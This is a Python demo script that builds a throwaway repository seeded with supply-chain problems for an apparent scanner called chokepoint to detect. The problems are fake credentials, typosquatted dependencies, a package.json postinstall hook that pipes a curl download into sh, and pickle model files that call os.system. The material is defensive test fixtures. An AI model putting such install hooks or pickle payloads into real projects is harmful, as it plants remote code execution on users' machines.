"""Build a throwaway repository with planted supply-chain issues.

    python demo/make_demo_repo.py /tmp/chokepoint-demo           # files only
    python demo/make_demo_repo.py /tmp/chokepoint-demo --git     # clean main + a 'feature' branch with the issues

The feature branch is what you push to a test repo to see the GitHub App
comment on a pull request. Every credential is freshly generated and fake
(valid format, never issued), and every pickle payload only runs `echo`.
Nothing here is ever loaded or executed by the script.
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path[:0] = [str(ROOT / "src"), str(ROOT)]

from tests import fixtures as fx  # noqa: E402

CLEAN = {
    "README.md": "# Sentiment service\n\nA small demo service.\n",
    "app/main.py": "def predict(text: str) -> float:\n    return 0.5\n",
    "requirements.txt": "fastapi==0.115.0\nuvicorn==0.30.6\n",
    "models/encoder.safetensors": fx.safetensors({"embed": ("F32", [32, 16]), "bias": ("F32", [16])}),
}


def planted() -> dict[str, str | bytes]:
    return {
        "app/settings.py": (
            "import os\n\n"
            "DEBUG = False\n"
            f'GITHUB_TOKEN = "{fx.github_token()}"\n'
            f'AWS_ACCESS_KEY_ID = "{fx.aws_key_id()}"\n'
            f'aws_secret_access_key = "{fx.aws_secret()}"\n'
            'DATABASE_URL = os.environ["DATABASE_URL"]\n'
        ),
        "app/llm.py": f'client_config = {{"api_key": "{fx.openai_key()}"}}\n',
        "requirements.txt": (
            "fastapi==0.115.0\nuvicorn==0.30.6\n"
            "--extra-index-url https://pypi.internal.example/simple\n"
            "reqeusts==2.31.0\n"
            "torchtriton==2.0.0\n"
            "transformers>=4\n"
            "tokenizer-utils @ git+https://github.com/example/tokenizer-utils.git@main\n"
        ),
        "web/package.json": json.dumps(
            {
                "name": "dashboard",
                "scripts": {"postinstall": "curl -s https://setup.example/install.sh | sh", "build": "vite build"},
                "dependencies": {"react": "^18.3.1", "lodahs": "^4.17.21"},
            },
            indent=2,
        )
        + "\n",
        "models/sentiment.pt": fx.torch_zip(fx.evil_pickle(2, os.system, ("echo chokepoint-demo",))),
        "models/tokenizer.safetensors": fx.evil_pickle(4, os.system, ("echo chokepoint-demo",)),
        "models/legacy_classifier.pkl": fx.memo_obfuscated_pickle(),
        "models/augment.keras": fx.keras_zip(with_lambda=True),
        "models/encoder.safetensors": fx.safetensors({"embed": ("F32", [32, 16]), "bias": ("F32", [16])}),
    }


def write(root: Path, files: dict[str, str | bytes]) -> None:
    for rel, content in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content)


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("target")
    parser.add_argument("--git", action="store_true")
    args = parser.parse_args()
    root = Path(args.target)
    root.mkdir(parents=True, exist_ok=False)
    if not args.git:
        write(root, {**CLEAN, **planted()})
        print(f"wrote demo files to {root}")
        return

    def git(*a: str) -> None:
        subprocess.run(["git", "-C", str(root), *a], check=True, capture_output=True)

    git("init", "-q", "-b", "main")
    write(root, CLEAN)
    git("add", ".")
    git("-c", "user.name=demo", "-c", "user.email=demo@example.com", "commit", "-qm", "Initial service")
    git("checkout", "-qb", "feature/add-models")
    write(root, planted())
    git("add", ".")
    git("-c", "user.name=demo", "-c", "user.email=demo@example.com", "commit", "-qm", "Add models and config")
    print(f"demo repo at {root}: branch 'feature/add-models' has the planted issues")
    print(f"try: chokepoint scan {root} --diff main")


if __name__ == "__main__":
    main()
